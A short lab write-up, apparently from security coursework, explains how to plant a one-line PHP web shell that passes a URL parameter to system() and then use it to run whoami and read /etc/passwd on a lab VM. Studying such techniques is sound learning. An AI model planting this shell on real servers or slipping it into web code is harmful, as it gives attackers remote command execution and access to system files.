First is how to get a PHP Shell. In the web server's /var/www/html or wherever the web page files are being kept, write a new .php file.

PHP uses `<?php` and `?>` as tags. It also has the `system()` function, which can take any command (that the user can execute) and execute it, spitting out the results (`exec()` does not give the results unless directed to).

PHP also has the built-in `$_Get['']` that can take user input either from the URL or within an html form. To start, write the following into a .php file:

`<?php`

`system($_GET['cmd']);`

`?>`

Then, with the webpage running, access the .php file with

`http://{ipofwebhost}/{nameofphp}.php?cmd=whoami`

This should return with the 'user' that is running the page (in the case of the lab, it was apache). We can also use other commands by simply passing them in where `whoami` would be. So the URL would look like perhaps the following:

`http://{IPOfWebHost}/{NameOfFile}.php?cmd=cat%20/etc/passwd`

Which, on the lab VM, will return the /etc/passwd file in the page. It needs the %20 instead of a space because the URL can't take spaces and other special characters like that (on chrome it automatically translated it).